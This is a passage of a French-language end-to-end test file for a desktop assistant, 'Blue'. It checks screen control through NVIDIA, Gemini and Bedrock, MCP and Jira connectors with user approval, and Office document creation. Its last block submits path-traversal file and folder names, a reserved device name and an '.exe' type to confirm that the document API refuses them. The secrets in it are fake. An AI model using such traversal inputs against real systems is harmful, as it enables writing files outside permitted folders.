    console.log('═══ LE PILOTAGE PAR L\'IA D\'NVIDIA, SANS CLAUDE (L\'APPLICATION)');
    {
      /* sans clé de Claude, l'IA de la discussion étant celle d'NVIDIA (« ia »: { « service »: « nvidia » }, sa clé dans
         ~/.blue/ia.cle) : le pilotage la prend d'elle-même (le propriétaire, 19/11/2026 : « je n'ai pas encore claude ;
         tout doit fonctionner avec nvidia ») ; la carte nomme NVIDIA, rien ne part avant « Commencer », la clé part en
         Bearer et jamais dans la page ; le modèle vise sur la grille de 0 à 1000, que Blue ramène à l'écran : sous Linux
         le clic et la frappe arrivent pour de vrai dans une fenêtre d'essai */
      const cleP = path.join(tmp, '.blue', 'pilote.cle'), cleI = path.join(tmp, '.blue', 'ia.cle'), avaitP = fs.existsSync(cleP) ? fs.readFileSync(cleP) : null;
      try { fs.unlinkSync(cleP); } catch (e) { }
      fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(cleI, 'nvapi-essai-secret\n');
      const geoN = await app.evaluate(async ({ BrowserWindow, screen }) => {
        const d = screen.getPrimaryDisplay(), wa = d.workArea;
        const w = new BrowserWindow({ x: wa.x + 20, y: Math.max(wa.y, Math.min(wa.y + 460, wa.y + wa.height - 280)), width: 460, height: 260, show: true, webPreferences: { contextIsolation: true } });
        await w.loadURL('data:text/html;charset=utf-8,' + encodeURIComponent('<!doctype html><body style="margin:0;font:16px sans-serif;background:#fff"><input id=champ style="position:absolute;left:30px;top:40px;width:300px;height:30px"><script>window.vu=[];champ.addEventListener("focus",()=>vu.push("champ"))</script></body>'));
        global.essaiNvidia = w; await new Promise(r => setTimeout(r, 500));
        const b = w.getContentBounds();
        return { champ: [b.x + 180, b.y + 55], ecran: [d.size.width, d.size.height] };
      });
      const grille = p => ({ x: Math.round(p[0] * 1000 / geoN.ecran[0]), y: Math.round(p[1] * 1000 / geoN.ecran[1]) });
      const fo = await fauxOuvert(tour => tour === 0 ? [appelO('n1', 'cliquer', grille(geoN.champ)), appelO('n2', 'taper', { texte: 'NVIDIA a écrit ici' })] : [appelO('n3', 'terminer', { resume: 'J\'ai écrit dans le champ.' })]);
      reglage({ ia: { service: 'nvidia', url: fo.url, modeles: ['nvidia/essai-discussion'] }, pilote: {} });
      const etatN = await page.evaluate(() => window.bureau.pilote.etat()), repsN = (await reps()).length, avantN = await app.evaluate(() => global.blueEtat.pilote.entrees.length);
      r = await dire('Prends la main et écris dans le champ de la fenêtre d\'essai');
      const carteN = r, avantCommencerN = fo.requetes.length;
      const okN = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okN) await okN.evaluate(b => b.click());
      /* la fin lue une fois Blue tout à fait écrite (02/12/2026 : lue 0,3 s après « Pour cette tâche : », elle s'écrivait
         encore, « 2 captures » sans la suite) */
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /J'ai écrit dans le champ\.[^]*Pour cette tâche :[^]*envoyées/.test(x.textContent)) && !window.blue.ile.engine.parle, repsN, { timeout: 25000, polling: 100 }).catch(() => {});
      await attendre(300);
      const finN = (await reps()).slice(repsN).filter(t => /J'ai écrit dans le champ/.test(t)).pop() || '';
      const vuN = await app.evaluate(async () => global.essaiNvidia.webContents.executeJavaScript('({ vu: window.vu, valeur: document.getElementById("champ").value })'));
      const entreesN = await app.evaluate(n => global.blueEtat.pilote.entrees.slice(n), avantN).catch(() => []);
      const q0N = (fo.requetes[0] || {}).corps || {}, pageSaitN = await page.evaluate(async () => { try { return JSON.stringify([await window.bureau.config(), await window.bureau.pilote.etat()]); } catch (e) { return 'absent'; } });
      chk(etatN.ia === 'NVIDIA' && etatN.cle === true && /^NVIDIA, nemotron/.test(etatN.service)
        && /Je prends la main sur votre écran/.test(carteN) && /captures d'écran partent vers l'IA d'NVIDIA \(NVIDIA, nemotron/.test(carteN) && avantCommencerN === 0
        && fo.requetes.length === 2 && (fo.requetes[0] || {}).cle === 'Bearer nvapi-essai-secret' && /nemotron/.test(q0N.model) && (q0N.tools || []).some(x => x.function && x.function.name === 'cliquer')
        && (REEL ? vuN.vu.includes('champ') && vuN.valeur === 'NVIDIA a écrit ici' : true) && /Pour cette tâche : 2 actions, 2 captures envoyées/.test(finN) && !/nvapi-essai-secret/.test(pageSaitN),
        'sans Claude, l\'IA d\'NVIDIA pilote : la carte la nomme, rien ne part avant « Commencer » ; ses fonctions et la clé du poste en Bearer' + (REEL ? ' ; sa grille de 0 à 1000 ramenée à l\'écran, le clic et la frappe arrivent pour de vrai dans la fenêtre d\'essai' : '') + ' ; la fin dit ce qui est fait et le compte ; la clé n\'est jamais dans la page',
        { etatN, carteN: carteN.slice(0, 260), avantCommencerN, n: fo.requetes.length, cle: (fo.requetes[0] || {}).cle, modele: q0N.model, vuN, entreesN: entreesN.length, finN: finN.slice(0, 200) });
      fo.fermer(); await app.evaluate(() => { if (global.essaiNvidia) global.essaiNvidia.destroy(); });
      try { fs.unlinkSync(cleI); } catch (e) { } if (avaitP) fs.writeFileSync(cleP, avaitP);
      reglage();
    }

    console.log('═══ LE PILOTAGE PAR GEMINI DE GOOGLE (29/11/2026)');
    {
      /* une clé de Google dans ~/.blue/ia.cle (le propriétaire, 29/11/2026 : « add this API key », une clé « AQ.… »), sans
         clé de Claude : Gemini fait la discussion et pilote ; la carte nomme Gemini, rien ne part avant « Commencer », la
         clé part en Bearer vers son adresse (ici le faux service, comme une passerelle), avec Gemini Flash, et jamais dans
         la page */
      const cleP = path.join(tmp, '.blue', 'pilote.cle'), cleI = path.join(tmp, '.blue', 'ia.cle'), avaitP = fs.existsSync(cleP) ? fs.readFileSync(cleP) : null;
      try { fs.unlinkSync(cleP); } catch (e) { }
      fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(cleI, 'AQ.Ab-fausse-cle-de-google-secrete\n');
      const fo = await fauxOuvert(() => [appelO('g1', 'terminer', { resume: 'Gemini a fini la tâche.' })]);
      reglage({ ia: { service: 'gemini', url: fo.url, dabord: false }, pilote: {} });
      const etatG = await page.evaluate(() => window.bureau.pilote.etat()), iaG = await page.evaluate(() => window.bureau.ia.etat()), repsG = (await reps()).length;
      const carteG = await dire('Prends la main et écris dans le champ de la fenêtre d\'essai'), avantG = fo.requetes.length;
      const okG = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okG) await okG.evaluate(b => b.click());
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /Gemini a fini la tâche/.test(x.textContent)), repsG, { polling: 100, timeout: 20000 }).catch(() => {});
      const finG = (await reps()).slice(repsG).filter(t => /Gemini a fini/.test(t)).pop() || '', q0G = (fo.requetes[0] || {}).corps || {};
      const pageSaitG = await page.evaluate(async () => { try { return JSON.stringify([await window.bureau.config(), await window.bureau.pilote.etat(), await window.bureau.ia.etat()]); } catch (e) { return 'absent'; } });
      chk(etatG.ia === 'Gemini' && etatG.cle === true && /^Gemini, gemini-flash-latest/.test(etatG.service) && iaG.ia === true && (iaG.modeles || []).map(m => m.nom).join() === 'Gemini Flash,Gemini Pro,Gemini Flash-Lite'
        && /captures d'écran partent vers Gemini, l'IA de Google \(Gemini, gemini-flash-latest/.test(carteG) && avantG === 0
        && fo.requetes.length >= 1 && (fo.requetes[0] || {}).cle === 'Bearer AQ.Ab-fausse-cle-de-google-secrete' && q0G.model === 'gemini-flash-latest' && (q0G.tools || []).some(x => x.function && x.function.name === 'cliquer')
        && /Gemini a fini la tâche/.test(finG) && !/fausse-cle-de-google/.test(pageSaitG),
        'une clé de Google sans Claude : Gemini fait la discussion et pilote ; la carte le nomme, rien ne part avant « Commencer », sa clé en Bearer avec Gemini Flash, jamais dans la page',
        { etatG, iaG, carteG: carteG.slice(0, 260), avantG, n: fo.requetes.length, cle: (fo.requetes[0] || {}).cle, modele: q0G.model, finG: finG.slice(0, 160) });
      fo.fermer();
      try { fs.unlinkSync(cleI); } catch (e) { } if (avaitP) fs.writeFileSync(cleP, avaitP);
      reglage();
    }

    console.log('═══ CLAUDE SUR AMAZON BEDROCK (LA DISCUSSION, LE PILOTAGE)');
    {
      /* blue.json choisit Bedrock pour la discussion et pour le pilotage ; la région se donne une fois (« bedrock ») ;
         l'adresse est celle du faux service (comme une passerelle, sur le poste) ; le jeton ne vient que du fichier
         ~/.blue/bedrock.cle, jamais de blue.json ni de la page */
      const adresse = 'http://127.0.0.1:' + fauxClaude.address().port + '/anthropic', jeton = path.join(tmp, '.blue', 'bedrock.cle');
      const lesReps = () => page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent));
      const etats = () => page.evaluate(async () => ({ ia: (await window.bureau.ia.etat()).ia, pilote: await window.bureau.pilote.etat() })).catch(e => ({ erreur: String(e && e.message || e), pilote: {} }));
      try { fs.unlinkSync(jeton); } catch (e) { }
      reglage({ ia: { service: 'bedrock', url: adresse, modeles: ['claude-opus-5-5'] }, pilote: { service: 'bedrock', url: adresse }, bedrock: { region: 'eu-west-3' } });
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(500);
      const avantC = claude.requetes.length, avantM = recus.length;
      /* sans identité AWS : l'IA n'est pas prête, le pilotage dit quoi poser, rien ne part */
      const sans = await etats();
      const ditSans = await dire('Prends la main et regarde ce qui est à l\'écran');
      fs.mkdirSync(path.dirname(jeton), { recursive: true }); fs.writeFileSync(jeton, 'jeton-du-poste\n');
      const avec = await etats(), rienParti = claude.requetes.length === avantC;
      /* la discussion : une demande qu'aucune règle ne prend part vers Bedrock, le nom du fichier masqué comme toujours */
      fs.writeFileSync(path.join(docs, 'note-bedrock.txt'), 'contenu secret\n');
      claude.scenario = () => [{ type: 'text', text: JSON.stringify({ reponse: 'Bedrock a répondu.', choix: 0 }) }];
      await dire('Peux-tu donner à note-bedrock.txt le nom autre-bedrock.txt ?'); r = await lireFin(/Bedrock a répondu\./);
      const qd = claude.requetes[avantC] || { corps: {}, chemin: '' }, cd = qd.corps, envoye = JSON.stringify(cd.messages || '');
      chk(sans.ia === false && sans.pilote.bedrock === true && sans.pilote.cle === false && sans.pilote.pret === false && /par Amazon Bedrock, il me faut une identité AWS/.test(ditSans) && /bedrock\.cle/.test(ditSans) && rienParti
        && avec.ia === true && avec.pilote.pret === true && avec.pilote.service === 'Amazon Bedrock, eu-west-3' && avec.pilote.modele === 'anthropic.claude-opus-5-5'
        && /Bedrock a répondu\./.test(r) && /^\/anthropic\/v1\/messages/.test(qd.chemin) && qd.cle === 'jeton-du-poste' && cd.model === 'anthropic.claude-opus-5-5' && Array.isArray(cd.system) && /FICHIER_1/.test(envoye) && !/note-bedrock|contenu secret/.test(JSON.stringify(cd)) && recus.length === avantM,
        'la discussion sur Amazon Bedrock, réglée dans blue.json : sans identité AWS l\'IA n\'est pas prête et le pilotage dit quoi poser, rien ne part ; avec le jeton du poste (~/.blue/bedrock.cle), la demande part vers Bedrock (son API Messages, le modèle au préfixe « anthropic. »), le nom du fichier toujours masqué',
        { sans, ditSans, avec, rienParti, r, chemin: qd.chemin, cle: qd.cle, modele: cd.model, envoye: envoye.slice(-400), autreService: recus.length - avantM });
      /* le pilotage : la carte dit où partent les captures ; puis le toolset, par le client de Bedrock */
      claude.scenario = () => [{ type: 'text', text: 'Rien à faire sur cet écran.' }];
      const avantP = claude.requetes.length;
      const carteB = await dire('Prends la main et regarde ce qui est à l\'écran');
      const okB = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okB) await okB.evaluate(b => b.click());
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /Rien à faire sur cet écran\.[^]*Pour cette tâche :/.test(x.textContent)), null, { timeout: 30000, polling: 200 }).catch(() => {});
      await attendre(500);
      const qp = claude.requetes[avantP] || { corps: {}, chemin: '', beta: '' }, finB = (await lesReps()).filter(t => /Rien à faire sur cet écran\./.test(t)).pop() || '';
      chk(/captures d'écran partent vers Claude \(Amazon Bedrock, eu-west-3\)/.test(carteB) && claude.requetes.length === avantP + 1 && /^\/anthropic\/v1\/messages/.test(qp.chemin) && qp.cle === 'jeton-du-poste' && qp.corps.model === 'anthropic.claude-opus-5-5'
        && qp.corps.fallbacks === undefined && /fallback-credit-2026-07-01/.test(qp.beta) && (qp.corps.tools || []).some(t => t.type === 'computer_toolset_20260801') && /Pour cette tâche :/.test(finB) && recus.length === avantM,
        'le pilotage sur Amazon Bedrock : la carte dit que les captures partent vers Claude par Amazon Bedrock et sa région ; à « Commencer », le toolset part par le client de Bedrock, avec le jeton du poste et le repli côté client',
        { carteB, n: claude.requetes.length - avantP, chemin: qp.chemin, cle: qp.cle, modele: qp.corps.model, beta: qp.beta, finB });
      claude.scenario = null; reglage(); try { fs.unlinkSync(jeton); } catch (e) { } try { fs.unlinkSync(path.join(docs, 'note-bedrock.txt')); } catch (e) { }
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
    }

    console.log('═══ LES SERVEURS MCP DANS LE PILOTAGE (L\'APPLICATION)');
    {
      /* le propriétaire, 18/11/2026. blue.json règle Edge (« mcp »: ["edge"]) ; en essai sa commande est le faux serveur
         (BLUE_BUREAU_MCP), sa liste d'outils et ses garde-fous gardés. La carte dit ce qui part ; à « Commencer », le
         serveur démarre, sans les secrets de Blue, et ses outils partent vers Claude avec le toolset ; la tâche suivante le
         reprend tel quel (une seule poignée de main) ; retiré des réglages, il s'arrête à la tâche d'après */
      const jA = path.join(tmp, 'mcp-journal.jsonl'), jAL = () => { try { return fs.readFileSync(jA, 'utf8').split('\n').filter(Boolean).map(l => JSON.parse(l)); } catch (e) { return []; } };
      const lesRepsM = () => page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent));
      const tacheM = async (fin) => {
        const carte = await dire('Prends la main et lis la page ouverte dans le navigateur');
        const okM = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
        if (okM) await okM.evaluate(b => b.click());
        await page.waitForFunction(re => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => new RegExp(re).test(x.textContent)), fin.source, { timeout: 30000, polling: 200 }).catch(() => {});
        /* la fin se lit une fois écrite (« Sans mes outils MCP » vient après le compte de la tâche) */
        await page.waitForFunction(() => !window.blue.ile.engine.parle && !document.getElementById('blueQ').disabled, null, { timeout: 15000, polling: 100 }).catch(() => {});
        await attendre(500);
        return { carte: carte, fin: (await lesRepsM()).filter(t => fin.test(t)).pop() || '' };
      };
      try { fs.unlinkSync(jA); } catch (e) { }
      reglage({ mcp: ['edge'] });
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(400);
      const etatM = await page.evaluate(() => window.bureau.pilote.etat()).catch(e => ({ erreur: e.message }));
      const avantCM = claude.requetes.length;
      claude.scenario = tour => tour === 0 ? [{ type: 'tool_use', id: 'toolu_mcp1', name: 'edge__browser_snapshot', input: {} }] : [{ type: 'text', text: 'Page lue dans Edge.' }];
      const t1 = await tacheM(/Page lue dans Edge\.[^]*Pour cette tâche :/);
      const q1 = claude.requetes[avantCM] || { corps: {} }, q2 = claude.requetes[avantCM + 1] || { corps: {} };
      const res1 = ((q2.corps.messages || []).slice(-1)[0] || {}).content || [], txt1 = JSON.stringify(res1);
      const avantCM2 = claude.requetes.length;
      const t2 = await tacheM(/Page lue dans Edge\.[^]*Pour cette tâche :/);
      const j2 = jAL(), demarres = await app.evaluate(() => global.blueEtat.mcp.demarres.slice());
      chk(etatM.cle === true && JSON.stringify(etatM.mcp) === '["Edge"]' && /captures d'écran partent vers Claude \([^)]*\), avec ce que lisent mes outils MCP \(Edge\) : le texte et la structure des fenêtres et des pages ; rien d'autre\./.test(t1.carte)
        && (q1.corps.tools || []).some(t => t.name === 'edge__browser_snapshot') && !(q1.corps.tools || []).some(t => /evaluate|file_upload/.test(t.name || '')) && (q1.corps.tools || []).some(t => t.type === 'computer_toolset_20260801')
        && /textbox \\"Nom\\"/.test(txt1) && /Page lue dans Edge\./.test(t1.fin) && !/Sans mes outils MCP/.test(t1.fin) && claude.requetes.length - avantCM2 === 2 && /Page lue dans Edge\./.test(t2.fin)
        && j2.filter(x => x.quoi === 'initialize').length === 1 && j2.filter(x => x.quoi === 'appel' && x.outil === 'browser_snapshot').length === 2 && JSON.stringify((j2.find(x => x.quoi === 'lance') || {}).secrets) === '[]' && demarres.filter(n => n === 'edge').length === 2,
        'les serveurs MCP réglés dans blue.json : la carte du pilotage dit que ce que lisent ses outils part aussi vers Claude ; à « Commencer », Edge (Playwright MCP) démarre sans les secrets de Blue, ses outils permis partent avec le toolset, et sa réponse revient à Claude ; la tâche suivante le reprend sans le relancer',
        { etatM, carte: t1.carte.slice(0, 260), outils: (q1.corps.tools || []).map(t => t.name || t.type), txt1: txt1.slice(0, 200), fin1: t1.fin.slice(0, 200), fin2: t2.fin.slice(0, 120), n2: claude.requetes.length - avantCM2, journal: j2.map(x => x.quoi + (x.outil ? ':' + x.outil : '')), demarres });
      /* retiré des réglages : à la tâche d'après, il s'arrête ; un serveur qui ne démarre pas laisse la tâche se faire sans lui, et c'est dit */
      reglage({ mcp: { edge: false, autre: { commande: path.join(tmp, 'absent-mcp'), outils: ['lire'] } } });
      claude.scenario = () => [{ type: 'text', text: 'Rien à lire ici.' }];
      const t3 = await tacheM(/Rien à lire ici\.[^]*Pour cette tâche :/);
      await attendre(2500);
      const j3 = jAL();
      chk(j3.some(x => x.quoi === 'fin') && /Rien à lire ici\./.test(t3.fin) && /Sans mes outils MCP : autre : « [^»]*absent-mcp » est introuvable sur ce poste/.test(t3.fin),
        'retiré des réglages, le serveur MCP s\'arrête à la tâche suivante ; un serveur qui ne démarre pas laisse la tâche se faire sans lui, et Blue le dit à la fin', { fin3: t3.fin.slice(0, 400), journal: j3.map(x => x.quoi).slice(-4) });
      claude.scenario = null; reglage();
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
    }

    console.log('═══ LES CONNECTEURS DANS L\'APPLICATION (JIRA, SANS ÉCRAN)');
    {
      /* le propriétaire, 18/11/2026. blue.json règle Jira (« mcp »: { « jira »: { « url » } }, ici le faux serveur, sur le
         poste) : une demande qui le nomme montre une carte (ce qui part vers Claude, la connexion dans le navigateur) ; à
         « Commencer », la page de connexion s'ouvre (l'essai la suit), Claude n'a que les outils de Jira, sans écran : la
         lecture passe, une création attend l'accord (refusée ici : rien n'est créé) ; la réponse reste sur le poste, et rien
         ne part vers l'IA de la discussion. Puis « connecte-moi », « déconnecte-moi » */
      let FD = null; try { FD = require('./faux-mcp-distant.cjs'); } catch (e) { }
      const fd = FD ? FD.creer() : null; if (fd) await fd.ecouter();
      reglage({ mcp: { jira: { url: fd ? fd.url() : 'http://127.0.0.1:9/mcp' } } });
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(400);
      const avantC = claude.requetes.length, avantR = recus.length, avantX = await app.evaluate(() => (global.blueEtat.mcp.connexions || []).length);
      claude.scenario = tour => tour === 0 ? [{ type: 'tool_use', id: 'toolu_j1', name: 'jira__searchIssues', input: { jql: 'assignee = currentUser() AND status = Open' } }]
        : tour === 1 ? [{ type: 'tool_use', id: 'toolu_j2', name: 'jira__createIssue', input: { project: 'BLUE', summary: 'Relancer le client' } }]
        : [{ type: 'text', text: 'Vous avez deux tickets ouverts : BLUE-12 et BLUE-15.' }];
      const carteJ = await dire('Dans Jira, quels sont mes tickets ouverts ?');
      const okJ = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okJ) await okJ.evaluate(b => b.click());
      let adresseJ = '';
      for (let i = 0; i < 100 && !adresseJ; i++) { await attendre(100); adresseJ = await app.evaluate((e, n) => (global.blueEtat.mcp.connexions || [])[n] || '', avantX).catch(() => ''); }
      const retourJ = adresseJ ? await suivre(adresseJ) : { statut: 0, texte: '' };
      const nonJ = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]', { timeout: 20000 }).catch(() => null);
      const accordJ = nonJ ? await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '') : '';
      if (nonJ) await nonJ.evaluate(b => b.click());
      await repFinie(/Vous avez deux tickets ouverts : BLUE-12 et BLUE-15\.[^]*Pour cette demande :/, 30000);
      const finJ = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
      const rqJ = claude.requetes.slice(avantC), cJ = (rqJ[0] || {}).corps || {}, outilsJ = (cJ.tools || []).map(t => t.name || t.type), mJ = JSON.stringify((cJ.messages || [])[0] || {});
      const resJ = id => { for (const r of rqJ) for (const m of (r.corps.messages || [])) for (const b of (Array.isArray(m.content) ? m.content : [])) if (b.type === 'tool_result' && b.tool_use_id === id) return b; return null; };
      const appelsJ = fd ? fd.etat.appels.map(x => x.outil + ':' + x.jeton.slice(0, 6)) : [];
      chk(/Je confie cette demande à Claude \([^)]*\), avec Jira \?/.test(carteJ) && /ce que Jira lui renvoie partent vers Claude ; rien d'autre de cet ordinateur/.test(carteJ) && /votre navigateur s'ouvre pour vous connecter à Jira/.test(carteJ)
        && !!adresseJ && /code_challenge_method=S256/.test(adresseJ) && retourJ.statut === 200 && /Blue est connecté à Jira/.test(retourJ.texte)
        && /Je peux faire « Créer un ticket » dans Jira \?/.test(accordJ) && /project : BLUE ; summary : Relancer le client/.test(accordJ)
        && /Vous avez deux tickets ouverts : BLUE-12 et BLUE-15\./.test(finJ) && /Pour cette demande : 1 appel à vos outils, environ/.test(finJ)
        && outilsJ.length === 4 && outilsJ.every(n => /^jira__/.test(n)) && !/"image"/.test(mJ) && /La demande : Dans Jira, quels sont mes tickets ouverts \?/.test(mJ)
        && !!resJ('toolu_j2') && resJ('toolu_j2').is_error && appelsJ.join() === 'searchIssues:acces-' && recus.length === avantR,
        'un connecteur réglé (Jira) : la carte dit ce qui part vers Claude et que la connexion se fait dans le navigateur ; à « Commencer », la page de connexion s\'ouvre (PKCE), Claude n\'a que les outils de Jira, sans écran ; la lecture passe, la création attend l\'accord avec ses arguments, et refusée, rien n\'est créé ; la réponse et son compte restent sur le poste ; rien ne part vers l\'IA de la discussion',
        { carte: carteJ.slice(0, 400), adresseJ: adresseJ.slice(0, 120), retour: retourJ.statut, accordJ: accordJ.slice(0, 200), fin: finJ.slice(0, 300), outilsJ, mJ: mJ.slice(0, 200), appelsJ, recus: recus.length - avantR });
      claude.scenario = null;
      const dejaJ = await dire('Connecte-moi à Jira');
      const carteD = await dire('Déconnecte-moi de Jira'); const finD = await confirmer();
      const etatD = await page.evaluate(() => window.bureau.connecteurs.etat()).catch(e => ({ erreur: e.message }));
      const carteJ2 = await dire('Dans Jira, quels sont mes tickets ouverts ?');
      const nonJ2 = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]', { timeout: 8000 }).catch(() => null); if (nonJ2) await nonJ2.evaluate(b => b.click());
      await attendre(800);
      /* se connecter à la demande : la carte, puis la page de connexion (l'essai la suit), et la fin dite ensuite */
      const avantX2 = await app.evaluate(() => (global.blueEtat.mcp.connexions || []).length);
      const carteCo = await dire('Connecte-moi à Jira');
      const okCo = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null); if (okCo) await okCo.evaluate(b => b.click());
      let adresseCo = '';
      for (let i = 0; i < 100 && !adresseCo; i++) { await attendre(100); adresseCo = await app.evaluate((e, n) => (global.blueEtat.mcp.connexions || [])[n] || '', avantX2).catch(() => ''); }
      if (adresseCo) await suivre(adresseCo);
      await repFinie(/je suis connecté à Jira/, 15000);
      const finCo = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
      chk(/Vous êtes déjà connecté à Jira\./.test(dejaJ) && /Je vous déconnecte de Jira \?/.test(carteD) && /je ne suis plus connecté à Jira/.test(finD)
        && Array.isArray(etatD.connecteurs) && etatD.connecteurs.length === 1 && etatD.connecteurs[0].connecte === false && /votre navigateur s'ouvre pour vous connecter à Jira/.test(carteJ2)
        && /Je vous connecte à Jira \? Votre navigateur s'ouvre sur sa page de connexion : je ne vois pas votre mot de passe\./.test(carteCo) && !!adresseCo
        && /C'est fait : je suis connecté à Jira \(4 outils, dont 2 qui ne font que lire\)\./.test(finCo) && (etatD.garde || /jusqu'à ce que Blue se ferme/.test(finCo)),
        'connecté, « connecte-moi à Jira » le dit ; « déconnecte-moi de Jira », après sa carte, oublie l\'accès gardé : la demande suivante repasse par la connexion ; « connecte-moi à Jira », après sa carte, ouvre la page de connexion et dit ses outils (et, si le système ne chiffre pas, que la connexion dure la session)', { dejaJ, carteD: carteD.slice(0, 160), finD, etatD, carteJ2: carteJ2.slice(0, 300), carteCo: carteCo.slice(0, 200), adresseCo: adresseCo.slice(0, 80), finCo });
      if (fd) await fd.fermer();
      reglage();
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(400);
    }

    console.log('═══ UN WORD, UN POWERPOINT, UN COURRIEL AVEC PIÈCE JOINTE');
    {
      /* le propriétaire, 13/11/2026. Le fichier se fabrique sur le poste, après sa carte, à côté de sa source, sans rien
         écraser ; « Annuler » le met à la corbeille. Le courriel se prépare : la messagerie s'ouvre sur le brouillon, la
         pièce jointe en place ; le processus principal revoit tout, et rien ne part vers l'IA */
      const avantO = recus.length, courriels = () => app.evaluate(() => (global.blueEtat.courriels || []).slice());
      fs.writeFileSync(f('notes-reunion.md'), MARKDOWN_ESSAI);
      const xmlOk = async b => { const z = dezip(b) || {}, l = Object.keys(z); return { pieces: l, casse: await page.evaluate(z => Object.keys(z).filter(k => !!new DOMParser().parseFromString(z[k], 'application/xml').querySelector('parsererror')), z), z: z }; };
      r = await dire('Transforme notes-reunion.md en Word');
      const carteW = r, avantW = fs.existsSync(f('notes-reunion.docx'));
      await confirmer(); r = await lireFin(/est créé dans Documents\./);
      let mot = null; try { mot = await xmlOk(fs.readFileSync(f('notes-reunion.docx'))); } catch (e) { }
      chk(/Je crée ce document Word dans Documents/.test(carteW) && /notes-reunion\.docx/.test(carteW) && /4 titres, 2 paragraphes, 5 points de liste, 1 tableau · depuis « notes-reunion\.md »/.test(carteW) && !avantW && /C'est fait : « notes-reunion\.docx » est créé dans Documents/.test(r)
        && !!mot && mot.pieces.length === 7 && !mot.casse.length && /Compte rendu du comité/.test(mot.z['word/document.xml']) && /<w:tbl>/.test(mot.z['word/document.xml']) && fs.readFileSync(f('notes-reunion.md'), 'utf8') === MARKDOWN_ESSAI,
        '« transforme notes-reunion.md en Word » : une carte dit ce qu\'il contiendra, rien avant « Créer » ; puis un vrai .docx à côté de sa source (une archive de sept pièces XML, toutes lisibles), la source intacte', { carteW, r, mot: mot && { pieces: mot.pieces, casse: mot.casse } });
      const offertW = await cliquerAnnuler(), parti = !fs.existsSync(f('notes-reunion.docx'));
      r = await dire('Fais une présentation de notes-reunion.md');
      const carteP = r; await confirmer(); r = await lireFin(/est créé dans Documents\./);
      let diapo = null; try { diapo = await xmlOk(fs.readFileSync(f('notes-reunion.pptx'))); } catch (e) { }
      chk(/^Annuler/.test(offertW || '') && parti && /Je crée cette présentation PowerPoint dans Documents/.test(carteP) && /4 diapositives : « Compte rendu du comité », puis « Décisions », « Prochaines étapes », « Budget »/.test(carteP) && /« notes-reunion\.pptx » est créé/.test(r)
        && !!diapo && diapo.pieces.filter(k => /^ppt\/slides\/slide\d+\.xml$/.test(k)).length === 4 && !diapo.casse.length && /<a:t>Décisions<\/a:t>/.test(diapo.z['ppt/slides/slide2.xml'] || ''),
        '« Annuler » met le document à la corbeille ; « fais une présentation de notes-reunion.md » : la carte dit ses diapositives, puis un vrai .pptx (une diapositive par titre, toutes ses pièces lisibles)', { offertW, parti, carteP, r, diapo: diapo && { n: diapo.pieces.length, casse: diapo.casse } });
      r = await dire('Crée un document Word « Compte rendu » avec : budget validé ; recrutement en janvier');
      const carteD = r; await page.evaluate(() => { const n = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (n) n.click(); }); await attendre(400);
      const sansContenu = await dire('Crée un document Word');
      await app.evaluate(({ clipboard }) => clipboard.writeText('# Note de service\n\nLe parking sera fermé lundi.'));
      const carteCopie = await dire('Fais un Word de ce que j\'ai copié'); await page.evaluate(() => { const n = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (n) n.click(); }); await attendre(400);
      /* le processus principal : un type, un nom à la bonne extension, un dossier permis, un texte borné ; un nom pris en donne un autre, jamais d'écrasement */
      const forge = await page.evaluate(async () => {
        const essai = async o => { try { const x = await window.bureau.documents.creer(Object.assign({ type: 'docx', texte: '# Essai\n\nUn texte.', titre: '', nom: 'forge.docx', dossier: { r: 0, p: '' }, libre: false }, o)); return 'créé : ' + x.nom; } catch (e) { return 'refusé'; } };
        return [await essai({ type: 'exe' }), await essai({ nom: 'forge.txt' }), await essai({ nom: '../forge.docx' }), await essai({ nom: 'CON.docx' }), await essai({ dossier: { r: 0, p: '../ailleurs' } }), await essai({ dossier: { r: 7, p: '' } }), await essai({ texte: 'x'.repeat(200001) }), await essai({ texte: '   ' }),
          await essai({ nom: 'notes-reunion.pptx', type: 'pptx' }), await essai({ nom: 'notes-reunion.pptx', type: 'pptx', libre: true })];
      });
